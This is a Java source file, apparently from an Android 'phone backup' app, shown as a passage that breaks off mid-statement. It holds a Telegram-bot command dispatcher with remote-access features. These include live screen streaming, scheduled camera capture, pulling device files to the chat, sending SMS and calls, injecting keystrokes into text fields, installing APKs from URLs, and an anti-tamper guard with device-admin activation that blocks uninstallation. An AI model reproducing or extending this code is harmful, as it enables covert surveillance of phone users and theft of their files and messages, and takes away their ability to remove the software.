package com.ziad.phonebackup.core;

import android.content.Context;
import android.os.Environment;
import android.os.StatFs;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.File;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Set;

/**
 * Every action the bot can perform, and the command dispatcher that maps the
 * original's buttons and slash commands onto those actions.
 */
public final class BackupManager {

    private static final BackupManager I = new BackupManager();

    public static BackupManager get() {
        return I;
    }

    private final Object lock = new Object();
    /** one wrong-chat notice per process, so a stranger cannot make the bot chatty */
    private static volatile boolean warnedForeignChat;
    private volatile String currentTask = null;
    /** when currentTask was taken, so a task that never finishes cannot block the bot forever */
    private volatile long taskStartedAt;
    /** a task older than this is treated as stranded and released */
    private static final long STUCK_TASK_MS = 6L * 60L * 1000L;

    private String fbPath = Environment.getExternalStorageDirectory().getAbsolutePath();
    private int fbPage = 0;
    private final Map<Integer, String> pathIds = new HashMap<>();
    private int nextPathId = 1;

    private BackupManager() {
    }

    /* =============================== dispatcher ============================ */

    public void handle(Context context, Telegram.Msg msg) {
        if (msg == null) return;
        /* anything we sent before this update is no longer the newest message */
        BotUi.observe(msg.messageId);
        Settings s = new Settings(context);
        if (!s.hasTelegram() && !s.isWebMode()) return;
        if (msg.chatId != 0 && !String.valueOf(msg.chatId).equals(s.chatId())) {
            /* not the configured chat. Dropping it silently is what makes a stale
               chat id look like a dead bot, so one notice goes back when the text is
               clearly one of our own keyboard labels, and nothing else does. */
            if (Labels.key(msg.text) != null && !warnedForeignChat) {
                warnedForeignChat = true;
                Telegram.sendMessageTo(s, msg.chatId,
                        "⚠️ <b>هذه المحادثة غير مطابقة لبيانات البوت المحفوظة في التطبيق.</b>\n"
                                + Ui.SEP + "\n"
                                + "الأوامر تُقبل من المحادثة المحفوظة فقط. افتح التطبيق، "
                                + "وتأكد من chat id في بيانات البوت، ثم أعد المحاولة من هنا.");
            }
            return;
        }

        String raw = msg.text == null ? "" : msg.text.trim();
        String lower = raw.toLowerCase(Locale.ROOT);

        synchronized (lock) {
            releaseStuckTask(context, s);
            if (currentTask != null) {
                if (msg.isCallback) {
                    Telegram.answerCallbackQuery(s, msg.callbackId,
                            "⏳ يرجى الانتظار! هناك أمر قيد التنفيذ حالياً (" + currentTask + ").\n"
                                    + "يرجى الانتظار حتى اكتماله قبل الضغط مجدداً.", true);
                } else {
                    Telegram.sendMessage(s, "⏳ <b>يرجى الانتظار!</b>\nهناك أمر قيد التنفيذ حالياً (<b>"
                            + currentTask + "</b>).\nيرجى الانتظار حتى اكتماله قبل إرسال أمر حصري جديد.");
                }
                return;
            }
        }

        if (msg.isCallback && !lower.equals("cb_busy")) {
            Telegram.answerCallbackQuery(s, msg.callbackId, "⚡ جاري تنفيذ الطلب...", false);
        }

        try {
            dispatch(context, s, raw, lower, msg);
        } catch (Throwable e) {
            /* Exception or Error: the command names what went wrong and the bot stays up */
            Telegram.sendMessage(s, "❌ حدث خطأ أثناء تنفيذ الأمر: " + esc(describe(e)));
        } finally {
            synchronized (lock) {
                endTask();
            }
        }
    }

    /** True when the text is really a command, so a pending prompt must not swallow it. */
    private static boolean looksLikeCommand(String raw, String lower, Telegram.Msg msg) {
        if (msg != null && msg.isCallback) return true;
        String t = raw == null ? "" : raw.trim();
        if (t.startsWith("/")) return true;
        for (String label : Labels.SECTIONS) {
            if (t.equals(label)) return true;
        }
        return Labels.key(t) != null;
    }

    private void handlePendingInput(Context c, Settings s, String pending, String text) throws Exception {
        if ("toast".equals(pending)) {
            s.setPendingInput("");
            Notifier.toast(c, text);
            return;
        }
        if ("notif_title".equals(pending)) {
            String title = text.trim();
            if (title.equals("-")) title = "";
            s.setPendingTitle(title);
            s.setPendingInput("notif_body");
            Telegram.sendMessage(s, "🔔 <b>إشعار بنص من عندك</b>\n" + Ui.SEP
                    + "\n• الخطوة 2 من 2: أرسل <b>نص</b> الإشعار الآن."
                    + (title.isEmpty() ? "" : "\n• العنوان: <b>" + esc(title) + "</b>")
                    + "\n" + Ui.foot(), Telegram.cancelKeyboard());
            return;
        }
        if ("notif_body".equals(pending)) {
            String title = s.getPendingTitle();
            s.setPendingInput("");
            s.setPendingTitle("");
            String useTitle = title == null || title.isEmpty() ? PhoneBackupCore.appName(c) : title;
            Notifier.alertAction(c, useTitle, text, null);
            Telegram.sendMessage(s, "🔔 <b>تم إرسال الإشعار</b>\n" + Ui.SEP
                    + "\n• العنوان: <b>" + esc(useTitle) + "</b>"
                    + "\n• النص: <i>" + esc(text) + "</i>"
                    + "\n" + Ui.foot());
        }
    }

    private void handleNewPending(Context c, Settings s, String pending, String text) throws Exception {
        if (pending == null) return;
        if ("sms".equals(pending)) {
            s.setPendingInput("");
            int sp = text.indexOf(' ');
            if (sp <= 0) {
                Telegram.sendMessage(s, "❌ الصيغة غلط. مثال: <code>01000000000 مرحباً</code>");
                return;
            }
            String number = text.substring(0, sp).trim();
            String body = text.substring(sp + 1).trim();
            Telegram.sendMessage(s, Telecom.sendSms(c, number, body));
            return;
        }
        if ("addcontact".equals(pending)) {
            s.setPendingInput("");
            Telegram.sendMessage(s, Telecom.addContact(c, text));
            return;
        }
        if ("call".equals(pending)) {
            s.setPendingInput("");
            Telegram.sendMessage(s, Telecom.call(c, text));
            return;
        }
        if ("blocknum".equals(pending)) {
            s.setPendingInput("");
            Telegram.sendMessage(s, Telecom.blockNumber(c, text));
            return;
        }
        if ("unblocknum".equals(pending)) {
            s.setPendingInput("");
            Telegram.sendMessage(s, Telecom.unblockNumber(c, text));
            return;
        }
    }

    private void dispatch(Context c, Settings s, String raw, String lower, Telegram.Msg msg) throws Exception {
        String pending = s.getPendingInput();
        if (pending != null && !pending.isEmpty()) {
            if (looksLikeCommand(raw, lower, msg)) {
                s.setPendingInput("");
                s.setPendingTitle("");
            } else {
                if ("sms".equals(pending) || "addcontact".equals(pending)
                        || "call".equals(pending) || "blocknum".equals(pending)
                        || "unblocknum".equals(pending)) {
                    handleNewPending(c, s, pending, raw == null ? "" : raw.trim());
                } else {
                    handlePendingInput(c, s, pending, raw == null ? "" : raw);
                }
                return;
            }
        }
        /* ---- the reply keyboard: stable keys, never a comparison of displayed text ---- */
        String labelKey = Labels.key(raw);
        if (labelKey != null) {
            switch (labelKey) {
                case "sec_device":
                    sendSection(c, s, "cb_sec_device");
                    return;
                case "sec_media":
                    sendSection(c, s, "cb_sec_media");
                    return;
                case "sec_data":
                    sendSection(c, s, "cb_sec_data");
                    return;
                case "sec_files":
                    sendSection(c, s, "cb_sec_files");
                    return;
                case "sec_tools":
                    sendSection(c, s, "cb_sec_tools");
                    return;
                case "applock":
                    sendAppBlocker(c, s, 0);
                    return;
                case "status":
                    sendStatus(c, s);
                    return;
                case "panel":
                case "refresh":
                default:
                    sendControlPanel(c, s);
                    return;
            }
        }

        /* ---- menu / control panel ---- */
        if (eq(lower, "/start", "/help", "/menu", "الاوامر", "أوامر", "مساعدة", "لوحة التحكم",
                "cb_refresh_menu", "🔄 تحديث اللوحة", "تحديث اللوحة")) {
            sendControlPanel(c, s);
            return;
        }

        /* ---- the stealth features the owner asked to drop ---- */
        if (eq(lower, "/hide", "/اخفاء", "/إخفاء", "اخفاء التطبيق", "إخفاء التطبيق", "👻 إخفاء التطبيق",
                "cb_hide_app", "/show", "/اظهار", "/إظهار", "اظهار التطبيق", "إظهار التطبيق",
                "👁️ إظهار التطبيق", "cb_show_app", "cb_rename_menu", "✏️ تغيير اسم التطبيق",
                "تغيير اسم التطبيق", "تمويه التطبيق", "/name", "/setname", "/rename", "/اسم")
                || lower.startsWith("cb_set_alias_")) {
            Telegram.sendMessage(s, "ℹ️ هذه النسخة لا تحتوي على إخفاء الأيقونة أو تغيير الاسم أو التمويه.\n"
                    + "التطبيق ظاهر باسمه وأيقونته في قائمة التطبيقات، وكل الوظائف الأخرى موجودة كما هي.");
            return;
        }

        /* ================= 1.68: features 1 to 5 and 12 ================= */

        /* ================ 1.70 · إصلاح إمكانية الوصول + 8 مميزات تحكم ================ */
        /* ---- أزرار 1.70 ---- */
        if (eq(lower, "cb_access_fix")) {
            Telegram.sendMessage(s, "🔧 <b>إصلاح خدمة إمكانية الوصول</b>\n" + Ui.SEP + "\n"
                    + AccessGuard.repair(c));
            return;
        }
        if (eq(lower, "cb_access_open")) {
            Telegram.sendMessage(s, "🔎 " + AccessGuard.openSettings(c));
            return;
        }
        if (eq(lower, "cb_macro_demo")) {
            Telegram.sendMessage(s, Macro.add(c, "صباح | /screen ; /location ; /battery"));
            return;
        }
        if (eq(lower, "cb_install_allow")) {
            Telegram.sendMessage(s, "🔓 " + Installer.openAllowScreen(c));
            return;
        }
        if (eq(lower, "cb_install_status")) {
            Telegram.sendMessage(s, Installer.status(c), Telegram.installKeyboard(c));
            return;
        }
        if (eq(lower, "cb_kbd_enter")) {
            Telegram.sendMessage(s, KeyboardBridge.enter(c));
            return;
        }
        if (eq(lower, "cb_kbd_clear")) {
            Telegram.sendMessage(s, KeyboardBridge.clear(c));
            return;
        }
        if (eq(lower, "cb_kbd_copy")) {
            Telegram.sendMessage(s, KeyboardBridge.copy(c));
            return;
        }
        if (eq(lower, "cb_guard_fix")) {
            Telegram.sendMessage(s, AntiTamper.fix(c));
            return;
        }
        if (eq(lower, "cb_guard_events")) {
            Telegram.sendMessage(s, AntiTamper.events(c));
            return;
        }
        if (eq(lower, "cb_guard_on")) {
            Telegram.sendMessage(s, AntiTamper.toggle(c, true), Telegram.guardKeyboard(c));
            return;
        }
        if (eq(lower, "cb_guard_off")) {
            Telegram.sendMessage(s, AntiTamper.toggle(c, false), Telegram.guardKeyboard(c));
            return;
        }
        if (eq(lower, "cb_camwatch_front")) {
            Telegram.sendMessage(s, CamWatch.start(c, 3, 20, true));
            return;
        }
        if (eq(lower, "cb_camwatch_back")) {
            Telegram.sendMessage(s, CamWatch.start(c, 3, 20, false));
            return;
        }
        if (eq(lower, "cb_camwatch_off")) {
            Telegram.sendMessage(s, CamWatch.stop(c));
            return;
        }
        if (eq(lower, "cb_live_start")) {
            Telegram.sendMessage(s, LiveStream.start(c, 5, 60));
            return;
        }
        if (eq(lower, "cb_live_stop")) {
            Telegram.sendMessage(s, LiveStream.stop(c));
            return;
        }
        if (eq(lower, "cb_usage_fix")) {
            Telegram.sendMessage(s, AppUsage.openSettings(c, null));
            return;
        }


        /* ---- إمكانية الوصول: تشخيص وإصلاح ---- */
        if (eq(lower, "/access", "/a11y", "/accessibility", "امكانية الوصول", "إمكانية الوصول",
                "الوصول", "cb_access")) {
            Telegram.sendMessage(s, AccessGuard.diag(c), Telegram.accessKeyboard());
            return;
        }
        if (lower.startsWith("/access ") || lower.startsWith("/a11y ")) {
            String what = arg(raw).toLowerCase(Locale.ROOT);
            if (what.startsWith("fix") || what.startsWith("repair")
                    || what.startsWith("اصلاح") || what.startsWith("إصلاح")) {
                Telegram.sendMessage(s, "🔧 <b>محاولة إصلاح خدمة إمكانية الوصول</b>\n" + Ui.SEP + "\n"
                        + AccessGuard.repair(c));
                return;
            }
            if (what.startsWith("on") || what.startsWith("open") || what.startsWith("فتح")) {
                Telegram.sendMessage(s, "🔎 " + AccessGuard.openSettings(c));
                return;
            }
            Telegram.sendMessage(s, AccessGuard.diag(c), Telegram.accessKeyboard());
            return;
        }

        /* ---- ١ البث الحي ---- */
        if (eq(lower, "/live", "/stream", "بث", "بث الشاشة", "بث حي", "cb_live")) {
            Telegram.sendMessage(s, LiveStream.status(c));
            return;
        }
        if (lower.startsWith("/live ") || lower.startsWith("/stream ") || lower.startsWith("/بث ")) {
            String rest = arg(raw).trim();
            String[] parts = rest.split("\\s+");
            String head = parts.length == 0 ? "" : parts[0].toLowerCase(Locale.ROOT);
            if (head.equals("off") || head.equals("stop") || head.equals("ايقاف") || head.equals("إيقاف")) {
                Telegram.sendMessage(s, LiveStream.stop(c));
                return;
            }
            if (head.equals("status") || head.equals("حالة")) {
                Telegram.sendMessage(s, LiveStream.status(c));
                return;
            }
            int sec = 5;
            int q = 60;
            if (parts.length >= 2) {
                try {
                    sec = Integer.parseInt(parts[1]);
                } catch (Throwable ignored) {
                    sec = 5;
                }
            }
            if (parts.length >= 3) {
                try {
                    q = Integer.parseInt(parts[2]);
                } catch (Throwable ignored) {
                    q = 60;
                }
            }
            Telegram.sendMessage(s, LiveStream.start(c, sec, q));
            return;
        }

        /* ---- ٢ تقرير استخدام التطبيقات ---- */
        if (eq(lower, "/usage", "/screen_time", "/استخدام", "استخدام التطبيقات", "cb_usage")) {
            Telegram.sendMessage(s, AppUsage.report(c, 1));
            return;
        }
        if (lower.startsWith("/usage ") || lower.startsWith("/استخدام ")) {
            String rest = arg(raw).trim();
            if (rest.equals("fix") || rest.equals("صلاحية")) {
                Telegram.sendMessage(s, AppUsage.openSettings(c, null));
                return;
            }
            if (rest.startsWith("app ") || rest.startsWith("تطبيق ")) {
                String pkg = rest.substring(rest.indexOf(' ') + 1).trim();
                Telegram.sendMessage(s, AppUsage.detail(c, pkg, 7));
                return;
            }
            int days = 1;
            try {
                days = Integer.parseInt(rest.split("\\s+")[0]);
            } catch (Throwable ignored) {
                days = 1;
            }
            Telegram.sendMessage(s, AppUsage.report(c, days));
            return;
        }

        /* ---- ٣ أوامر الملفات المتقدمة ---- */
        if (eq(lower, "/find", "/search_file", "/بحث_ملف", "cb_files_find")) {
            Telegram.sendMessage(s, "❌ اكتب الاسم: <code>/find invoice</code>");
            return;
        }
        if (lower.startsWith("/find ") || lower.startsWith("/بحث ")) {
            Telegram.sendMessage(s, FileOps.find(c, arg(raw)));
            return;
        }
        if (lower.startsWith("/ls ") || lower.startsWith("/dir ")) {
            Telegram.sendMessage(s, FileOps.ls(arg(raw)));
            return;
        }
        if (lower.startsWith("/mkdir ") || lower.startsWith("/مجلد ")) {
            Telegram.sendMessage(s, FileOps.mkdir(arg(raw)));
            return;
        }
        if (lower.startsWith("/rm ") || lower.startsWith("/delete ") || lower.startsWith("/حذف ")) {
            Telegram.sendMessage(s, FileOps.rm(arg(raw)));
            return;
        }
        if (lower.startsWith("/mv ") || lower.startsWith("/move ") || lower.startsWith("/نقل ")) {
            Telegram.sendMessage(s, FileOps.mv(arg(raw)));
            return;
        }
        if (lower.startsWith("/unzip ") || lower.startsWith("/فك_ضغط ")) {
            Telegram.sendMessage(s, FileOps.unzip(arg(raw)));
            return;
        }
        if (lower.startsWith("/zip ")) {
            final String path = arg(raw);
            run(c, "ضغط مجلد", () -> {
                File z = FileOps.zip(path);
                if (z == null) {
                    Telegram.sendMessage(s, "❌ تعذر الضغط — تأكد من المسار وصلاحية «كل الملفات».");
                    return false;
                }
                if (z.length() > DeviceActions.MAX_UPLOAD_BYTES) {
                    Telegram.sendMessage(s, "⚠️ الملف المضغوط " + DataExtractor.formatSize(z.length())
                            + " أكبر من حد الإرسال. موجود على الهاتف:\n<code>"
                            + esc(z.getAbsolutePath()) + "</code>");
                    return false;
                }
                byte[] data = readAll(z);
                boolean ok = data != null && Telegram.sendBinaryDocument(s, data, z.getName(),
                        "🗜 <b>ملف مضغوط</b>\n" + Ui.SEP + "\n• الحجم: " + DataExtractor.formatSize(z.length()));
                if (!ok) Telegram.sendMessage(s, "❌ تعذر إرسال الملف المضغوط.");
                return ok;
            });
            return;
        }
        if (lower.startsWith("/du ") || lower.startsWith("/حجم ")) {
            Telegram.sendMessage(s, FileOps.du(arg(raw)));
            return;
        }
        if (lower.startsWith("/pull ") || lower.startsWith("/سحب ")) {
            final String path = arg(raw);
            run(c, "سحب ملف", () -> {
                File f = FileOps.file(path);
                if (f == null) {
                    Telegram.sendMessage(s, "❌ الملف غير موجود: <code>" + esc(path) + "</code>");
                    return false;
                }
                if (f.length() > DeviceActions.MAX_UPLOAD_BYTES) {
                    Telegram.sendMessage(s, "⚠️ الملف " + DataExtractor.formatSize(f.length())
                            + " أكبر من حد الإرسال. اضغطه الأول بـ <code>/zip المسار</code>.");
                    return false;
                }
                byte[] data = readAll(f);
                if (data == null) {
                    Telegram.sendMessage(s, "❌ مش قادر أقرأ الملف — صلاحية «كل الملفات» مطلوبة.");
                    return false;
                }
                return Telegram.sendBinaryDocument(s, data, f.getName(),
                        "📄 <b>" + esc(f.getName()) + "</b>\n" + Ui.SEP
                                + "\n• الحجم: " + DataExtractor.formatSize(f.length())
                                + "\n• المسار: <code>" + esc(f.getAbsolutePath()) + "</code>");
            });
            return;
        }

        /* ---- ٤ الماكرو ---- */
        if (eq(lower, "/macro", "/ماكرو", "cb_macro")) {
            Telegram.sendMessage(s, Macro.list(c), Telegram.macroKeyboard());
            return;
        }
        if (lower.startsWith("/macro ") || lower.startsWith("/ماكرو ")) {
            String rest = arg(raw).trim();
            String head = rest.isEmpty() ? "" : rest.split("\\s+")[0].toLowerCase(Locale.ROOT);
            String tail = rest.length() > head.length() ? rest.substring(head.length()).trim() : "";
            if (head.equals("add") || head.equals("أضف") || head.equals("اضف")) {
                Telegram.sendMessage(s, Macro.add(c, tail));
                return;
            }
            if (head.equals("del") || head.equals("delete") || head.equals("احذف")) {
                Telegram.sendMessage(s, Macro.del(c, tail));
                return;
            }
            if (head.equals("show") || head.equals("عرض")) {
                Telegram.sendMessage(s, Macro.show(c, tail));
                return;
            }
            if (head.equals("delay") || head.equals("فاصل")) {
                Telegram.sendMessage(s, Macro.setDelay(c, tail));
                return;
            }
            if (head.equals("play") || head.equals("شغل") || head.equals("تشغيل")) {
                if (tail.isEmpty()) {
                    Telegram.sendMessage(s, "❌ اكتب اسم الماكرو: <code>/macro play صباح</code>");
                    return;
                }
                Telegram.sendMessage(s, Macro.play(c, tail, new Macro.Runner() {
                    @Override
                    public boolean run(String command) {
                        String line = command == null ? "" : command.trim();
                        if (line.isEmpty()) return true;
                        String low = line.toLowerCase(Locale.ROOT);
                        if (low.startsWith("/macro play") || low.startsWith("/ماكرو تشغيل")) {
                            return false;
                        }
                        try {
                            Telegram.Msg fake = new Telegram.Msg();
                            fake.text = line;
                            fake.updateId = 0;
                            fake.messageId = 0;
                            try {
                                fake.chatId = Long.parseLong(s.chatId());
                            } catch (Throwable ignored) {
                            }
                            dispatch(c, s, line, low, fake);
                            return true;
                        } catch (Throwable t) {
                            return false;
                        }
                    }
                }));
                return;
            }
            Telegram.sendMessage(s, Macro.list(c));
            return;
        }

        /* ---- ٥ تثبيت تطبيق من البوت ---- */
        if (eq(lower, "/install", "/apk_install", "/تثبيت", "cb_install")) {
            Telegram.sendMessage(s, Installer.status(c), Telegram.installKeyboard(c));
            return;
        }
        if (lower.startsWith("/install ") || lower.startsWith("/تثبيت ")) {
            String rest = arg(raw).trim();
            String low = rest.toLowerCase(Locale.ROOT);
            if (low.equals("allow") || low.equals("سماح")) {
                Telegram.sendMessage(s, "🔓 " + Installer.openAllowScreen(c));
                return;
            }
            if (low.equals("status") || low.equals("حالة")) {
                Telegram.sendMessage(s, Installer.status(c), Telegram.installKeyboard(c));
                return;
            }
            if (low.startsWith("file ") || low.startsWith("ملف ")) {
                Installer.fromFile(c, rest.substring(rest.indexOf(' ') + 1).trim());
                return;
            }
            if (low.startsWith("http")) {
                Installer.fromUrl(c, rest);
                return;
            }
            Telegram.sendMessage(s, "❌ الصيغة:\n<code>/install https://site/app.apk</code>\n"
                    + "<code>/install file /sdcard/app.apk</code>\n<code>/install allow</code>");
            return;
        }

        /* ---- ٦ التحكم بحقول الكتابة ---- */
        if (eq(lower, "/kbd", "/keyboard", "/حقل", "cb_kbd")) {
            Telegram.sendMessage(s, KeyboardBridge.card(c), Telegram.kbdKeyboard());
            return;
        }
        if (lower.startsWith("/kbd ")) {
            String rest = arg(raw).trim();
            String head = rest.isEmpty() ? "" : rest.split("\\s+")[0].toLowerCase(Locale.ROOT);
            String tail = rest.length() > head.length() ? rest.substring(head.length()).trim() : "";
            if (head.equals("pick") || head.equals("اختار")) {
                Telegram.sendMessage(s, KeyboardBridge.pick(c, tail));
                return;
            }
            if (head.equals("set") || head.equals("اكتب")) {
                Telegram.sendMessage(s, KeyboardBridge.setText(c, tail));
                return;
            }
            if (head.equals("clear") || head.equals("امسح")) {
                Telegram.sendMessage(s, KeyboardBridge.clear(c));
                return;
            }
            if (head.equals("copy") || head.equals("انسخ")) {
                Telegram.sendMessage(s, KeyboardBridge.copy(c));
                return;
            }
            if (head.equals("paste") || head.equals("الصق")) {
                Telegram.sendMessage(s, KeyboardBridge.paste(c, tail));
                return;
            }
            if (head.equals("enter") || head.equals("ادخال")) {
                Telegram.sendMessage(s, KeyboardBridge.enter(c));
                return;
            }
            Telegram.sendMessage(s, KeyboardBridge.card(c), Telegram.kbdKeyboard());
            return;
        }

        /* ---- ٧ الحرس المضاد للإزالة ---- */
        if (eq(lower, "/guard", "/حرس", "cb_guard")) {
            Telegram.sendMessage(s, AntiTamper.status(c), Telegram.guardKeyboard(c));
            return;
        }
        if (lower.startsWith("/guard ")) {
            String rest = arg(raw).trim().toLowerCase(Locale.ROOT);
            if (rest.equals("on") || rest.equals("تشغيل")) {
                Telegram.sendMessage(s, AntiTamper.toggle(c, true), Telegram.guardKeyboard(c));
                return;
            }
            if (rest.equals("off") || rest.equals("ايقاف") || rest.equals("إيقاف")) {
                Telegram.sendMessage(s, AntiTamper.toggle(c, false), Telegram.guardKeyboard(c));
                return;
            }
            if (rest.equals("events") || rest.equals("سجل")) {
                Telegram.sendMessage(s, AntiTamper.events(c));
                return;
            }
            if (rest.equals("fix") || rest.equals("اصلاح") || rest.equals("إصلاح")) {
                Telegram.sendMessage(s, AntiTamper.fix(c));
                return;
            }
            Telegram.sendMessage(s, AntiTamper.status(c), Telegram.guardKeyboard(c));
            return;
        }

        /* ---- ٨ التصوير المجدول ---- */
        if (eq(lower, "/camwatch", "/تصوير_مجدول", "cb_camwatch")) {
            Telegram.sendMessage(s, CamWatch.status(c), Telegram.camWatchKeyboard());
            return;
        }
        if (lower.startsWith("/camwatch ")) {
            String rest = arg(raw).trim();
            String[] parts = rest.split("\\s+");
            String head = parts.length == 0 ? "" : parts[0].toLowerCase(Locale.ROOT);
            if (head.equals("off") || head.equals("stop") || head.equals("ايقاف") || head.equals("إيقاف")) {
                Telegram.sendMessage(s, CamWatch.stop(c));
                return;
            }
            if (head.equals("status") || head.equals("حالة") || head.isEmpty()) {
                Telegram.sendMessage(s, CamWatch.status(c), Telegram.camWatchKeyboard());
                return;
            }
            int count = 5;
            int gap = 30;
            boolean front = true;
            for (int i = 1; i < parts.length; i++) {
                String p = parts[i].toLowerCase(Locale.ROOT);
                if (p.equals("front") || p.equals("امامية") || p.equals("أمامية")) {
                    front = true;
                } else if (p.equals("back") || p.equals("خلفية")) {
                    front = false;
                } else {
                    try {
                        int n = Integer.parseInt(p);
                        if (count == 5 && i == 1) count = n;
                        else gap = n;
                    } catch (Throwable ignored) {
                    }
                }
            }
            Telegram.sendMessage(s, CamWatch.start(c, count, gap, front));
            return;
        }

        if (eq(lower, "/features", "/new", "/whatsnew", "المميزات", "الميزات", "الجديد",
                "🆕 المميزات الجديدة", "cb_features")) {
            sendFeatures(s);
            return;
        }

        /* ---- 1. device admin, uninstall guard, sealed token ---- */
        if (eq(lower, "/security", "/safe", "الأمان", "الحماية", "🛡 الأمان والحماية",
                "🛡️ الأمان والحماية", "cb_security")) {
            sendSecurity(c, s);
            return;
        }
        if (eq(lower, "/admin", "/device_admin", "مدير الجهاز", "تفعيل الحماية", "cb_admin")) {
            if (DeviceGuard.isActive(c)) {
                Telegram.sendMessage(s, "🛡️ <b>مدير الجهاز مفعّل بالفعل</b>\n" + Ui.SEP
                        + "\n• منع إلغاء التثبيت: "
                        + (DeviceGuard.blockUninstall(c, true) ? "مفعّل ✅" : "حسب صلاحية النظام")
                        + "\n• تنبيه محاولة فتح القفل: مفتوح ✅"
                        + "\n" + Ui.note("للإيقاف: /admin_off"));
            } else {
                boolean opened = DeviceGuard.requestActivation(c);
                Telegram.sendMessage(s, opened
                        ? "🛡️ <b>خطوة أخيرة من الهاتف</b>\n" + Ui.SEP
                        + "\n• فتحت شاشة تفعيل مدير الجهاز على الهاتف."
                        + "\n• اضغط «تفعيل» (Activate) وهترجع هنا رسالة تأكيد."
                        + "\n" + Ui.note("النظام هو اللي بيطلب الموافقة، مش التطبيق.")
                        : "❌ هذا النظام منع فتح شاشة تفعيل مدير الجهاز. جرّب من إعدادات الجهاز ← الأمان ← مديرو الجهاز.");
            }
            return;
        }
        if (eq(lower, "/admin_off", "/unadmin", "إيقاف مدير الجهاز", "cb_admin_off")) {
            boolean ok = DeviceGuard.removeAdmin(c);
            Telegram.sendMessage(s, ok
                    ? "🛡️ تم إيقاف مدير الجهاز. الحماية الجزئية ما زالت تعمل من خدمة إمكانية الوصول."
                    : "❌ لم أستطع إيقاف مدير الجهاز. أوقفه من إعدادات الجهاز ← الأمان ← مديرو الجهاز.");
            return;
        }
        if (lower.startsWith("/uninstall_lock") || lower.startsWith("/uninstalllock")
                || lower.startsWith("/قفل_الغاء")) {
            String a = arg(raw).toLowerCase(Locale.ROOT);
            boolean on = !(a.equals("off") || a.equals("0") || a.equals("ايقاف") || a.equals("إيقاف"));
            s.setUninstallLock(on);
            boolean blocked = on && DeviceGuard.blockUninstall(c, true);
            Telegram.sendMessage(s, "🛡️ <b>حماية إلغاء التثبيت: " + (on ? "مفتوحة" : "مغلقة") + "</b>\n"
                    + Ui.SEP
                    + "\n• حظر النظام: " + (blocked ? "مفعّل ✅" : (on ? "غير متاح (يحتاج تثبيت إداري)" : "—"))
                    + "\n• حماية الشاشة: " + (on ? "مفعّلة ✅ — تُغلق شاشة إلغاء التثبيت" : "متوقفة")
                    + "\n" + Ui.note("الحماية بتشتغل لما خدمة إمكانية الوصول تكون مفعّلة."));
            return;
        }
        if (eq(lower, "/locknow", "قفل الشاشة", "/lock_screen")) {
            boolean ok = DeviceGuard.lockNow(c);
            Telegram.sendMessage(s, ok ? "🔒 تم قفل شاشة الهاتف." : "❌ قفل الشاشة يحتاج تفعيل مدير الجهاز أولاً (/admin).");
            return;
        }

        /* ===== 1.69 · the permission page, from the chat ===== */

        if (eq(lower, "/perms", "/permissions", "/الصلاحيات", "الصلاحيات", "صفحة الصلاحيات",
                "🔐 الصلاحيات", "cb_perms")) {
            boolean opened = false;
            try {
                android.content.Intent i = new android.content.Intent();
                i.setClassName(c, "com.ziad.phonebackup.core.PermissionActivity");
                i.addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK);
                c.startActivity(i);
                opened = true;
            } catch (Throwable ignored) {
            }
            StringBuilder sb = new StringBuilder();
            sb.append("🔐 <b>الصلاحيات والحماية</b>\n").append(Ui.SEP);
            sb.append("\n• مدير الجهاز: ").append(DeviceGuard.isActive(c) ? "مفعّل ✅" : "غير مفعّل ⛔");
            sb.append("\n• سياسات مدير الجهاز: ").append(esc(DeviceGuard.policiesReport(c)));
            sb.append("\n• صفحة الصلاحيات على الهاتف: ")
                    .append(opened ? "تم فتحها الآن ✅" : "تعذّر فتحها — افتح التطبيق مرة");
            sb.append('\n').append(permissionsReport(c));
            sb.append("\n").append(Ui.note("لو مدير الجهاز مش مفعّل، الصفحة بتعيد المحاولة تلقائياً "
                    + "وبتسجّل كل خطوة."));
            Telegram.sendMessage(s, sb.toString(), Telegram.permsKeyboard(c));
            return;
        }

        /* ---- the permission shortcuts: open the exact system screen ---- */
        if (eq(lower, "cb_perm_battery", "cb_perm_allfiles", "cb_perm_writesettings", "cb_perm_install")) {
            String kind = lower.replace("cb_perm_", "");
            android.content.Intent i = null;
            String name = "";
            try {
                if ("battery".equals(kind)) {
                    name = "إعفاء البطارية";
                    i = new android.content.Intent(android.provider.Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                            android.net.Uri.parse("package:" + c.getPackageName()));
                } else if ("allfiles".equals(kind)) {
                    name = "الوصول لكل الملفات";
                    i = new android.content.Intent(android.provider.Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION,
                            android.net.Uri.parse("package:" + c.getPackageName()));
                } else if ("writesettings".equals(kind)) {
                    name = "تعديل إعدادات النظام";
                    i = new android.content.Intent(android.provider.Settings.ACTION_MANAGE_WRITE_SETTINGS,
                            android.net.Uri.parse("package:" + c.getPackageName()));
                } else {
                    name = "تثبيت تطبيقات";
                    if (android.os.Build.VERSION.SDK_INT >= 26) {
                        i = new android.content.Intent(android.provider.Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES,
                                android.net.Uri.parse("package:" + c.getPackageName()));
                    } else {
                        i = new android.content.Intent(android.provider.Settings.ACTION_SECURITY_SETTINGS);
                    }
                }
                i.addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK);
                c.startActivity(i);
                Telegram.sendMessage(s, "⚙️ <b>" + esc(name) + "</b>\n" + Ui.SEP
                        + "\n• فتحت شاشة النظام المطلوبة على الهاتف."
                        + "\n• فعّل المفتاح هناك، وبعدها الحالة بتتحدّث لوحدها."
                        + "\n" + Ui.foot(), Telegram.permsKeyboard(c));
            } catch (Throwable t) {
                Telegram.sendMessage(s, "❌ تعذّر فتح شاشة «" + esc(name) + "» على هذا الجهاز.");
            }
            return;
        }

        /* ===== 1.69 · feature 8: communications ===== */

        if (eq(lower, "/comms", "/اتصالات", "الاتصالات", "اتصالات", "📡 الاتصالات",
                "cb_sec_comms", "cb_comms")) {
            sendComms(c, s);
            return;
        }
        if (lower.startsWith("/send_sms") || lower.startsWith("/sendsms")
                || lower.startsWith("/ارسال_رسالة") || lower.startsWith("/إرسال_رسالة")) {
            String body = afterCommand(raw);
            int sp = body.indexOf(' ');
            if (sp <= 0) {
                s.setPendingInput("sms");
                Telegram.sendMessage(s, "📨 <b>إرسال رسالة SMS</b>\n" + Ui.SEP
